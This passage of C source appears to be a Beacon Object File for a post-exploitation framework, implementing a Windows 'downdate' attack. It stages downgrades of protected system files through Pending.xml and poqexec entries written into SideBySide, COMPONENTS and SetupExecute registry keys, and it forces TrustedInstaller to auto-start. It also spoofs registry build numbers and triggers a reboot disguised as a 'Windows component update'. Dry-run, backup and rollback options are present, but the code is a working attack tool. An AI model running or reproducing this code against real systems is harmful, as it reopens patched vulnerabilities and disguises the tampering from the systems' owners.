            for (size_t k = 0; s[k]; k++) {
                char c = s[k];
                const char *rep = NULL;
                if (c == '&') rep = "&amp;";
                else if (c == '<') rep = "&lt;";
                else if (c == '>') rep = "&gt;";
                if (rep) KERNEL32$WriteFile(hf, rep, (DWORD)dd_strlen(rep), &w, NULL);
                else KERNEL32$WriteFile(hf, &c, 1, &w, NULL);
            }
        }
        KERNEL32$WriteFile(hf, p3, (DWORD)dd_strlen(p3), &w, NULL);
    }
    if (!gle) {
        if (!KERNEL32$WriteFile(hf, tail, (DWORD)dd_strlen(tail), &w, NULL)) gle = KERNEL32$GetLastError();
    }
    KERNEL32$CloseHandle(hf);
    return gle;
}

/* SCM start-type set (returns 1 ok, else 0) */
static int set_ti_start(DWORD start_type, DWORD *prev_start) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, "TrustedInstaller", SERVICE_CHANGE_CONFIG | SERVICE_QUERY_CONFIG);
    if (!svc) { ADVAPI32$CloseServiceHandle(scm); return 0; }
    if (prev_start) {
        DWORD rstart = 0;
        if (reg_read_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\TrustedInstaller", "Start", &rstart) && rstart >= 1 && rstart <= 4)
            *prev_start = rstart;
        else {
            BYTE qbuf[256];
            DWORD need = 0;
            dd_memset(qbuf, 0, sizeof(qbuf));
            if (ADVAPI32$QueryServiceConfigA(svc, qbuf, sizeof(qbuf), &need))
                *prev_start = *(DWORD *)(qbuf + 4);
            else
                *prev_start = 2;
        }
        if (*prev_start < 1 || *prev_start > 4) *prev_start = 2;
    }
    BOOL ok = ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, start_type, SERVICE_NO_CHANGE,
                                           NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    ADVAPI32$CloseServiceHandle(svc);
    ADVAPI32$CloseServiceHandle(scm);
    return ok ? 1 : 0;
}

static int register_pending_keys(const char *xml_path, int no_ti) {
    int ok = 1;
    if (!no_ti) {
        DWORD prev = 0;
        if (set_ti_start(SERVICE_AUTO_START, &prev)) {
            reg_write_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate", "ti_start", prev);
            uout("[+] TrustedInstaller set to auto-start (previous start type %lu saved)\n", (unsigned long)prev);
        } else {
            uout("[!] Failed to set TrustedInstaller auto-start via SCM (gle=%lu)\n", (unsigned long)KERNEL32$GetLastError());
            ok = 0;
        }
    }

    /* PoqexecCmdline: <win>\\System32\\poqexec.exe /display_progress \\??\\<xml_path> */
    char cmdline[900];
    char win[64];
    win[0] = 0;
    if (KERNEL32$GetEnvironmentVariableA("SystemRoot", win, sizeof(win)) == 0 || !win[0])
        dd_copy(win, "C:\\Windows", sizeof(win));
    dd_copy(cmdline, win, sizeof(cmdline));
    dd_append(cmdline, "\\System32\\poqexec.exe /display_progress \\??\\", sizeof(cmdline));
    dd_append(cmdline, xml_path, sizeof(cmdline));

    if (reg_write_multisz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration",
                          "PoqexecCmdline", cmdline)) {
        uout("[+] Registered PoqexecCmdline (SideBySide\\Configuration): %s\n", cmdline);
    } else {
        uout("[-] Failed to write PoqexecCmdline (SideBySide\\Configuration)\n");
        ok = 0;
    }
    /* Windows 11 24H2+/25H2 CBS Startup reads PoqexecCmdline from HKLM\COMPONENTS\Configuration */
    if (reg_write_components_poq(cmdline)) {
        uout("[+] Registered PoqexecCmdline (COMPONENTS\\Configuration)\n");
    } else {
        uout("[!] Optional COMPONENTS\\Configuration PoqexecCmdline not written (non-fatal; SideBySide + SetupExecute set)\n");
    }
    /* poqexec.exe is a native NT image ("cannot be run in Win32 mode") — register directly in SetupExecute
     * so smss.exe runs it in native mode before CBS/TiWorker startup touches servicing state. */
    char se_cmd[960];
    dd_copy(se_cmd, win, sizeof(se_cmd));
    dd_append(se_cmd, "\\System32\\poqexec.exe /display_progress /noreboot \\??\\", sizeof(se_cmd));
    dd_append(se_cmd, xml_path, sizeof(se_cmd));
    if (reg_add_setup_execute(se_cmd)) {
        uout("[+] Added poqexec to SetupExecute (native smss launch): %s\n", se_cmd);
    } else {
        uout("[-] Failed to write SetupExecute\n");
        ok = 0;
    }

    enable_priv("SeBackupPrivilege");
    enable_priv("SeRestorePrivilege");
    LONG lrc = ADVAPI32$RegLoadKeyA(HKEY_LOCAL_MACHINE, "COMPONENTS", "C:\\Windows\\System32\\config\\COMPONENTS");
    if (lrc != 0 && lrc != 183) {
        uout("[-] RegLoadKey(HKLM\\COMPONENTS) failed (rc=%ld). Aborting identifier write.\n", (long)lrc);
        return 0;
    }
    /* 32 WCHARs in UTF-16LE = 64 bytes (no extra trailing byte: odd byte count fails RtlAllocateLUnicodeString parity check) */
    BYTE idbuf[64];
    const char *id = PENDING_ID;
    for (int i = 0; i < 32; i++) { idbuf[2 * i] = (BYTE)id[i]; idbuf[2 * i + 1] = 0; }
    HKEY ch = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_SET_VALUE, &ch) == 0) {
        LONG rc = ADVAPI32$RegSetValueExA(ch, "PendingXmlIdentifier", 0, REG_BINARY, idbuf, 64);
        ADVAPI32$RegCloseKey(ch);
        if (rc == 0) uout("[+] Set HKLM\\COMPONENTS\\PendingXmlIdentifier\n");
        else { uout("[-] Failed to set PendingXmlIdentifier (rc=%ld)\n", (long)rc); ok = 0; }
    } else {
        uout("[-] Cannot open HKLM\\COMPONENTS for write after hive load\n");
        ok = 0;
    }
    return ok;
}

static void print_info(void) {
    char cbuild[64], cbn[64], prod[128], disp[64];
    DWORD ubr = 0;
    cbuild[0] = cbn[0] = prod[0] = disp[0] = 0;
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuild", cbuild, sizeof(cbuild));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "CurrentBuildNumber", cbn, sizeof(cbn));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "ProductName", prod, sizeof(prod));
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "DisplayVersion", disp, sizeof(disp));
    reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion", "UBR", &ubr);
    uout("[*] Product: %s (%s)\n", prod[0] ? prod : "?", disp[0] ? disp : "?");
    uout("[*] Registry build: CurrentBuild=%s CurrentBuildNumber=%s UBR=%lu (%s.%lu)\n",
         cbuild, cbn, (unsigned long)ubr, cbuild[0] ? cbuild : "0", (unsigned long)ubr);

    OSVERSIONINFOW vi;
    dd_memset(&vi, 0, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (NTDLL$RtlGetVersion(&vi) == 0)
        uout("[*] RtlGetVersion (ntoskrnl): %lu.%lu.%lu\n", (unsigned long)vi.dwMajorVersion,
             (unsigned long)vi.dwMinorVersion, (unsigned long)vi.dwBuildNumber);

    uout("[*] Elevated admin: %s | VBS configured: %s\n", BeaconIsAdmin() ? "yes" : "no", is_vbs_running() ? "yes" : "no");

    DWORD tistart = 0;
    if (reg_read_dword(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\TrustedInstaller", "Start", &tistart))
        uout("[*] TrustedInstaller Start=%lu\n", (unsigned long)tistart);

    char poq[600];
    poq[0] = 0;
    if (reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\SideBySide\\Configuration", "PoqexecCmdline", poq, sizeof(poq)))
        uout("[*] Existing PoqexecCmdline: %s\n", poq);
    HKEY ch = NULL;
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "COMPONENTS", 0, KEY_READ, &ch) == 0) {
        ADVAPI32$RegCloseKey(ch);
        uout("[*] HKLM\\COMPONENTS hive is loaded\n");
    }
    const char *usvcs[5] = { "wuauserv", "WaaSMedicSvc", "UsoSvc", "BITS", "DoSvc" };
    uout("[*] Update services Start values:");
    for (int i = 0; i < 5; i++) {
        char sk[128], sv[64];
        DWORD st = 0;
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_append(sk, usvcs[i], sizeof(sk));
        int has = reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &st);
        if (has) {
            char num[16]; int k = 0; DWORD v = st;
            if (!v) num[k++] = '0';
            char rev[16]; int r = 0;
            while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
            while (r) num[k++] = rev[--r];
            num[k] = 0;
            dd_copy(sv, " ", sizeof(sv)); dd_append(sv, usvcs[i], sizeof(sv)); dd_append(sv, "=", sizeof(sv)); dd_append(sv, num, sizeof(sv));
        } else {
            dd_copy(sv, " ", sizeof(sv)); dd_append(sv, usvcs[i], sizeof(sv)); dd_append(sv, "=?", sizeof(sv));
        }
        uout("%s", sv);
    }
    uout("\n");
    if (reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU", "NoAutoUpdate", &ubr))
        uout("[*] Policy NoAutoUpdate=%lu\n", (unsigned long)ubr);
}

static int resolve_auto_group(Pair *pairs, int npairs, Cand *cands, int coherent, int force) {
    int auto_idx[MAX_PAIRS];
    int nauto = 0;
    for (int i = 0; i < npairs; i++) {
        pairs[i].is_auto = (dd_icmp(pairs[i].src, "auto") == 0 || pairs[i].src[0] == 0);
        if (pairs[i].is_auto) auto_idx[nauto++] = i;
    }
    if (nauto == 0) return 1;

    /* One shared pass over WinSxS collecting up to MAX_CANDS oldest unique versions per auto file */
    char base[MAX_PAIRS][32];
    for (int a = 0; a < nauto; a++) {
        dd_copy(base[a], basename_a(pairs[auto_idx[a]].dst), sizeof(base[a]));
        dd_memset(&cands[a * MAX_CANDS], 0, sizeof(Cand) * MAX_CANDS);
    }

    HANDLE hf = INVALID_HANDLE_VALUE;
    WIN32_FIND_DATAA fd;
    dd_memset(&fd, 0, sizeof(fd));
    hf = KERNEL32$FindFirstFileA("C:\\Windows\\WinSxS\\*", &fd);
    if (hf == INVALID_HANDLE_VALUE) {
        uout("[-] FindFirstFile on WinSxS failed (gle=%lu)\n", (unsigned long)KERNEL32$GetLastError());
        return 0;
    }
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (fd.cFileName[0] == '.') continue;
        char dirp[600], full[640];
        dd_copy(dirp, "C:\\Windows\\WinSxS\\", sizeof(dirp));
        dd_append(dirp, fd.cFileName, sizeof(dirp));
        for (int a = 0; a < nauto; a++) {
            dd_copy(full, dirp, sizeof(full));
            dd_append(full, "\\", sizeof(full));
            dd_append(full, base[a], sizeof(full));
            if (!file_exists(full)) {
                /* MUI resources in WinSxS can sit under <component>\en-US\<name> */
                dd_copy(full, dirp, sizeof(full));
                dd_append(full, "\\en-US\\", sizeof(full));
                dd_append(full, base[a], sizeof(full));
                if (!file_exists(full)) continue;
            }
            DWORD ms = 0, ls = 0;
            if (!read_file_ver(full, &ms, &ls)) continue;
            Cand *arr = &cands[a * MAX_CANDS];
            int found = 0, cnt = 0, maxi = 0;
            for (int k = 0; k < MAX_CANDS; k++) {
                if (arr[k].ms || arr[k].ls || arr[k].path[0]) {
                    cnt++;
                    if (arr[k].ms > arr[maxi].ms || (arr[k].ms == arr[maxi].ms && arr[k].ls > arr[maxi].ls))
                        maxi = k;
                    if (arr[k].ms == ms && arr[k].ls == ls) { found = 1; break; }
                }
            }
            if (found) continue;
            int slot = -1;
            if (cnt < MAX_CANDS) {
                for (int k = 0; k < MAX_CANDS; k++) {
                    if (!arr[k].path[0]) { slot = k; break; }
                }
            } else {
                if (ms < arr[maxi].ms || (ms == arr[maxi].ms && ls < arr[maxi].ls)) slot = maxi;
            }
            if (slot >= 0) {
                arr[slot].ms = ms;
                arr[slot].ls = ls;
                dd_copy(arr[slot].path, full, sizeof(arr[slot].path));
            }
        }
    } while (KERNEL32$FindNextFileA(hf, &fd));
    KERNEL32$FindClose(hf);

    /* Find oldest common (ms, ls) across all auto entries */
    int best_a = -1, best_k = -1;
    DWORD bms = 0xffffffffu, bls = 0xffffffffu;
    for (int a = 0; a < nauto; a++) {
        Cand *arr = &cands[a * MAX_CANDS];
        for (int k = 0; k < MAX_CANDS; k++) {
            if (!arr[k].path[0]) continue;
            DWORD ms = arr[k].ms, ls = arr[k].ls;
            if (ms > bms || (ms == bms && ls > bls)) continue;
            if (ms == bms && ls == bls && best_a != -1) continue;
            /* check presence in all other auto entries */
            int all = 1;
            for (int b = 0; b < nauto; b++) {
                if (b == a) continue;
                Cand *ob = &cands[b * MAX_CANDS];
                int has = 0;
                for (int j = 0; j < MAX_CANDS; j++) {
                    if (ob[j].path[0] && ob[j].ms == ms && ob[j].ls == ls) { has = 1; break; }
                }
                if (!has) { all = 0; break; }
            }
            if (all) { bms = ms; bls = ls; best_a = a; best_k = k; }
        }
    }

    if (best_a >= 0) {
        char vs[40];
        ver_str(bms, bls, vs, sizeof(vs));
        uout("[+] Coherent WinSxS suite selected: common revision %s (oldest shared by all %d files)\n", vs, nauto);
        for (int a = 0; a < nauto; a++) {
            Cand *arr = &cands[a * MAX_CANDS];
            int found = 0;
            for (int k = 0; k < MAX_CANDS; k++) {
                if (arr[k].path[0] && arr[k].ms == bms && arr[k].ls == bls) {
                    Pair *p = &pairs[auto_idx[a]];
                    dd_copy(p->res, arr[k].path, sizeof(p->res));
                    p->sms = bms; p->sls = bls; p->has_sver = 1;
                    found = 1;
                    break;
                }
            }
            if (!found) return 0;
        }
        return 1;
    }

    if (coherent && !force) {
        uout("[-] REFUSED: no common WinSxS revision shared by all %d auto files (no files written). "
             "Use --force to fall back to per-file oldest (mixed-CU risk) or supply explicit sources.\n", nauto);
        return 0;
    }

    uout("[!] Falling back to per-file oldest WinSxS versions (NOT suite-coherent — mixed build risk)\n");
    for (int a = 0; a < nauto; a++) {
        Pair *p = &pairs[auto_idx[a]];
        Cand *arr = &cands[a * MAX_CANDS];
        int best = -1;
        DWORD mms = 0xffffffffu, mls = 0xffffffffu;
        for (int k = 0; k < MAX_CANDS; k++) {
            if (!arr[k].path[0]) continue;
            if (arr[k].ms < mms || (arr[k].ms == mms && arr[k].ls < mls)) {
                mms = arr[k].ms; mls = arr[k].ls; best = k;
            }
        }
        if (best < 0) {
            uout("[-] No WinSxS candidate found for %s\n", p->dst);
            return 0;
        }
        dd_copy(p->res, arr[best].path, sizeof(p->res));
        p->sms = arr[best].ms; p->sls = arr[best].ls; p->has_sver = 1;
    }
    return 1;
}

static int append_manifest(const char *backup_dir, Pair *pairs, int npairs) {
    char mpath[600];
    dd_copy(mpath, backup_dir, sizeof(mpath));
    dd_append(mpath, "\\manifest.txt", sizeof(mpath));
    HANDLE hf = KERNEL32$CreateFileA(mpath, GENERIC_WRITE, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    KERNEL32$SetFilePointer(hf, 0, NULL, 2 /* FILE_END */);
    DWORD w = 0;
    for (int i = 0; i < npairs; i++) {
        KERNEL32$WriteFile(hf, pairs[i].dst, (DWORD)dd_strlen(pairs[i].dst), &w, NULL);
        KERNEL32$WriteFile(hf, "\r\n", 2, &w, NULL);
    }
    KERNEL32$CloseHandle(hf);
    return 1;
}

static int read_manifest(const char *backup_dir, char *dsts, int maxd) {
    char mpath[600];
    dd_copy(mpath, backup_dir, sizeof(mpath));
    dd_append(mpath, "\\manifest.txt", sizeof(mpath));
    HANDLE hf = KERNEL32$CreateFileA(mpath, GENERIC_READ, 1 /* FILE_SHARE_READ */, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return -1;
    char *buf = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 32768);
    if (!buf) { KERNEL32$CloseHandle(hf); return -1; }
    DWORD r = 0;
    KERNEL32$ReadFile(hf, buf, 32760, &r, NULL);
    KERNEL32$CloseHandle(hf);
    int n = 0;
    size_t pos = 0;
    while (pos < r && n < maxd) {
        size_t start = pos;
        while (pos < r && buf[pos] != '\n' && buf[pos] != '\r') pos++;
        size_t len = pos - start;
        while (pos < r && (buf[pos] == '\n' || buf[pos] == '\r')) pos++;
        if (len == 0 || len >= 520) continue;
        char tmp[520];
        dd_memcpy(tmp, buf + start, len);
        tmp[len] = 0;
        int dup = 0;
        for (int i = 0; i < n; i++) if (dd_icmp(dsts + i * 520, tmp) == 0) { dup = 1; break; }
        if (!dup) {
            dd_copy(dsts + n * 520, tmp, 520);
            n++;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
    return n;
}

static int do_stage(Pair *pairs, int npairs, int flags, int reboot_timeout, const char *backup_dir) {
    if (npairs <= 0 || npairs > MAX_PAIRS) {
        uout("[-] Stage needs 1..%d file pairs (got %d)\n", MAX_PAIRS, npairs);
        return 0;
    }
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: Downdate stage requires an elevated Administrator token.\n");
        return 0;
    }

    int dry = (flags & F_DRYRUN) != 0;
    int force = (flags & F_FORCE) != 0;
    int coherent = (flags & F_COHERENT) != 0;
    if (is_vbs_running() && !force) {
        uout("[!] WARNING: VBS / DeviceGuard is enabled. Downgrading ntoskrnl/CI can break boot with VBS UEFI locks.\n");
        uout("[!] Use --force only if you accept that risk on this VM (snapshot recommended).\n");
        if (!dry) {
            uout("[-] REFUSED on non-dry-run with VBS enabled unless --force is passed.\n");
            return 0;
        }
    }

    for (int i = 0; i < npairs; i++) {
        pairs[i].is_auto = (dd_icmp(pairs[i].src, "auto") == 0 || pairs[i].src[0] == 0) ? 1 : 0;
        if (!file_exists(pairs[i].dst)) {
            uout("[-] Destination file does not exist: %s\n", pairs[i].dst);
            return 0;
        }
        pairs[i].has_dver = read_file_ver(pairs[i].dst, &pairs[i].dms, &pairs[i].dls);
        if (!pairs[i].is_auto) {
            if (!file_exists(pairs[i].src)) {
                uout("[-] Source file does not exist: %s\n", pairs[i].src);
                return 0;
            }
            dd_copy(pairs[i].res, pairs[i].src, sizeof(pairs[i].res));
            pairs[i].has_sver = read_file_ver(pairs[i].res, &pairs[i].sms, &pairs[i].sls);
        }
    }

    int has_auto = 0;
    for (int i = 0; i < npairs; i++) if (pairs[i].is_auto) has_auto = 1;
    if (has_auto) {
        Cand *cands = (Cand *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY,
                                                sizeof(Cand) * MAX_PAIRS * MAX_CANDS);
        if (!cands) { uout("[-] Out of memory for candidate table\n"); return 0; }
        uout("[*] Scanning WinSxS once for %s versions...\n", coherent ? "suite-coherent" : "per-file oldest");
        int ok = resolve_auto_group(pairs, npairs, cands, coherent, force);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, cands);
        if (!ok) return 0;
    }

    int usable = 0;
    for (int i = 0; i < npairs; i++) {
        char sv[40], dv[40];
        if (pairs[i].has_sver) ver_str(pairs[i].sms, pairs[i].sls, sv, sizeof(sv)); else dd_copy(sv, "?", sizeof(sv));
        if (pairs[i].has_dver) ver_str(pairs[i].dms, pairs[i].dls, dv, sizeof(dv)); else dd_copy(dv, "?", sizeof(dv));
        uout("[*] Plan: %s  (%s)  ->  %s  (%s)\n", pairs[i].res, sv, pairs[i].dst, dv);
        if (pairs[i].has_sver && pairs[i].has_dver) {
            unsigned int sb = (pairs[i].sls >> 16) & 0xffffu, su = pairs[i].sls & 0xffffu;
            unsigned int db = (pairs[i].dls >> 16) & 0xffffu, du = pairs[i].dls & 0xffffu;
            int not_older = 0;
            if (sb >= 10000u && db >= 10000u) not_older = (sb > db || (sb == db && su >= du)) ? 1 : 0;
            else not_older = (pairs[i].sms > pairs[i].dms || (pairs[i].sms == pairs[i].dms && pairs[i].sls >= pairs[i].dls)) ? 1 : 0;
            if (not_older) {
                if (!force) {
                    uout("[-] REFUSED: source version %s is not older than destination %s (pass --force to allow).\n", sv, dv);
                    return 0;
                }
                uout("[!] Source version >= destination (%s >= %s) — allowed by --force\n", sv, dv);
            }
        }
        usable++;
    }

    if (dry) {
        uout("[+] DRY-RUN complete: %d pair(s) validated. Nothing was written and no reboot will occur.\n", usable);
        return 1;
    }

    ensure_dir("C:\\ProgramData\\downdate");
    ensure_dir(backup_dir);
    for (int i = 0; i < npairs; i++) {
        char bpath[600];
        dd_copy(bpath, backup_dir, sizeof(bpath));
        dd_append(bpath, "\\", sizeof(bpath));
        dd_append(bpath, basename_a(pairs[i].dst), sizeof(bpath));
        if (file_exists(bpath)) {
            uout("[*] Backup already exists (keeping original pre-downgrade copy): %s\n", bpath);
        } else if (KERNEL32$CopyFileA(pairs[i].dst, bpath, 1)) {
            uout("[+] Backed up %s -> %s\n", pairs[i].dst, bpath);
        } else {
            uout("[-] REFUSED: backup copy failed for %s (gle=%lu). Aborting before Pending.xml.\n",
                 pairs[i].dst, (unsigned long)KERNEL32$GetLastError());
            return 0;
        }
    }
    append_manifest(backup_dir, pairs, npairs);

    char xml_path[600];
    dd_copy(xml_path, backup_dir, sizeof(xml_path));
    dd_append(xml_path, "\\Pending.xml", sizeof(xml_path));
    DWORD wrc = write_pending_xml(xml_path, pairs, npairs);
    if (wrc != 0) {
        uout("[-] Failed to write Pending.xml at %s (gle=%lu)\n", xml_path, (unsigned long)wrc);
        return 0;
    }
    uout("[+] Wrote %s (%d HardlinkFile entries)\n", xml_path, npairs);

    int reg_ok = register_pending_keys(xml_path, (flags & F_NO_TI_START) != 0);
    if (!reg_ok) {
        uout("[-] Pending XML staged, but one or more registry steps failed. DO NOT REBOOT until fixed.\n");
        return 0;
    }

    uout("[+] Downgrade STAGED. Files are NOT changed yet — poqexec applies them during the next boot.\n");
    uout("[+] Rollback command after reboot: downdate rollback (restores backups staged above).\n");

    if (flags & F_REBOOT) {
        enable_priv("SeShutdownPrivilege");
        uout("[*] Initiating system reboot in %d second(s)...\n", reboot_timeout);
        if (!ADVAPI32$InitiateSystemShutdownA(NULL, (LPSTR)"Windows component update", (DWORD)reboot_timeout, 1, 1))
            uout("[-] InitiateSystemShutdown failed (gle=%lu). Reboot manually: shutdown /r /t 0\n",
                 (unsigned long)KERNEL32$GetLastError());
    } else {
        uout("[*] No auto-reboot (pass --reboot to reboot now, or run: shutdown /r /t 0).\n");
    }
    return 1;
}

static int do_rollback(Pair *in_pairs, int in_count, int flags, int reboot_timeout, const char *backup_dir) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: rollback requires an elevated Administrator token.\n");
        return 0;
    }
    Pair *pairs = (Pair *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Pair) * MAX_PAIRS);
    if (!pairs) return 0;
    int n = 0;

    if (in_count > 0) {
        for (int i = 0; i < in_count && n < MAX_PAIRS; i++) {
            dd_copy(pairs[n].dst, in_pairs[i].dst, sizeof(pairs[n].dst));
            n++;
        }
    } else {
        char *dsts = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_PAIRS * 520);
        if (!dsts) {
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        int rc = read_manifest(backup_dir, dsts, MAX_PAIRS);
        if (rc <= 0) {
            uout("[-] No rollback manifest at %s\\manifest.txt (pass explicit --file destinations or --backup-dir)\n", backup_dir);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, dsts);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        for (int i = 0; i < rc && n < MAX_PAIRS; i++) {
            dd_copy(pairs[n].dst, dsts + i * 520, 520);
            n++;
        }
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, dsts);
    }

    if (n == 0) {
        uout("[-] Nothing to roll back.\n");
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 0;
    }

    int valid = 0;
    for (int i = 0; i < n; i++) {
        dd_copy(pairs[i].res, backup_dir, sizeof(pairs[i].res));
        dd_append(pairs[i].res, "\\", sizeof(pairs[i].res));
        dd_append(pairs[i].res, basename_a(pairs[i].dst), sizeof(pairs[i].res));
        if (!file_exists(pairs[i].res)) {
            uout("[-] Missing backup file for %s: %s\n", pairs[i].dst, pairs[i].res);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        DWORD sms = 0, sls = 0, dms = 0, dls = 0;
        char sv[40], dv[40];
        int hs = read_file_ver(pairs[i].res, &sms, &sls);
        int hd = read_file_ver(pairs[i].dst, &dms, &dls);
        if (hs) ver_str(sms, sls, sv, sizeof(sv)); else dd_copy(sv, "?", sizeof(sv));
        if (hd) ver_str(dms, dls, dv, sizeof(dv)); else dd_copy(dv, "?", sizeof(dv));
        uout("[*] Restore: %s (%s)  ->  %s (%s)\n", pairs[i].res, sv, pairs[i].dst, dv);
        valid++;
    }

    if (flags & F_DRYRUN) {
        uout("[+] DRY-RUN rollback OK (%d files).\n", valid);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 1;
    }

    char xml_path[600];
    dd_copy(xml_path, backup_dir, sizeof(xml_path));
    dd_append(xml_path, "\\Rollback.xml", sizeof(xml_path));
    DWORD wrc = write_pending_xml(xml_path, pairs, n);
    if (wrc != 0) {
        uout("[-] Failed to write %s (gle=%lu)\n", xml_path, (unsigned long)wrc);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 0;
    }

    int no_ti = (flags & F_NO_TI_START) != 0;
    int ok = register_pending_keys(xml_path, 1);
    if (!no_ti) {
        DWORD prev = 2;
        reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate", "ti_start", &prev);
        if (prev < 1 || prev > 4) prev = 2;
        if (set_ti_start(prev, NULL))
            uout("[+] Restored TrustedInstaller start type to %lu\n", (unsigned long)prev);
    }

    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
    if (!ok) {
        uout("[-] Rollback registry registration incomplete — check errors above before reboot.\n");
        return 0;
    }
    uout("[+] Rollback STAGED (%s). Reboot to apply.\n", xml_path);
    if (flags & F_REBOOT) {
        enable_priv("SeShutdownPrivilege");
        ADVAPI32$InitiateSystemShutdownA(NULL, (LPSTR)"Downdate rollback", (DWORD)reboot_timeout, 1, 1);
    }
    return 1;
}

static int do_spoof(const char *build_str, int ubr, int flags) {
    const char *cv = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion";
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: build spoof registry write requires Administrator.\n");
        return 0;
    }
    if (flags & F_RESTORE_VER) {
        char ob[64];
        DWORD ou = 0;
        ob[0] = 0;
        if (!reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", ob, sizeof(ob)) ||
            !reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "UBR", &ou)) {
            uout("[-] No saved build spoof backup found under HKLM\\SOFTWARE\\downdate\\ver\n");
            return 0;
        }
        reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", ob);
        reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuildNumber", ob);
        reg_write_dword(HKEY_LOCAL_MACHINE, cv, "UBR", ou);
        uout("[+] Restored registry CurrentBuild=%s UBR=%lu\n", ob, (unsigned long)ou);
        return 1;
    }

    if (!build_str || !build_str[0] || ubr < 0) {
        uout("[-] spoof requires a numeric build (e.g. 22621) and UBR (e.g. 3155)\n");
        return 0;
    }
    /* Save originals once */
    char cb[64];
    DWORD ou = 0;
    cb[0] = 0;
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", cb, sizeof(cb));
    if (!cb[0]) {
        char realb[64];
        realb[0] = 0;
        reg_read_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", realb, sizeof(realb));
        reg_read_dword(HKEY_LOCAL_MACHINE, cv, "UBR", &ou);
        if (realb[0]) {
            reg_write_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", realb);
            reg_write_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "UBR", ou);
        }
    }
    if (flags & F_DRYRUN) {
        uout("[+] DRY-RUN: would set CurrentBuild/CurrentBuildNumber=%s UBR=%d (RtlGetVersion unchanged)\n", build_str, ubr);
        return 1;
    }
    int ok = reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", build_str);
    ok &= reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuildNumber", build_str);
    ok &= reg_write_dword(HKEY_LOCAL_MACHINE, cv, "UBR", (DWORD)ubr);
    if (!ok) {
        uout("[-] Failed to write one or more CurrentVersion values\n");
        return 0;
    }
    uout("[+] Registry build spoofed to %s.%d (CurrentBuild, CurrentBuildNumber, UBR).\n", build_str, ubr);
    uout("[*] Note: RtlGetVersion() still reports the real ntoskrnl build; this only affects registry/winver readers.\n");
    uout("[*] Restore with: downdate spoof --restore\n");
    return 1;
}


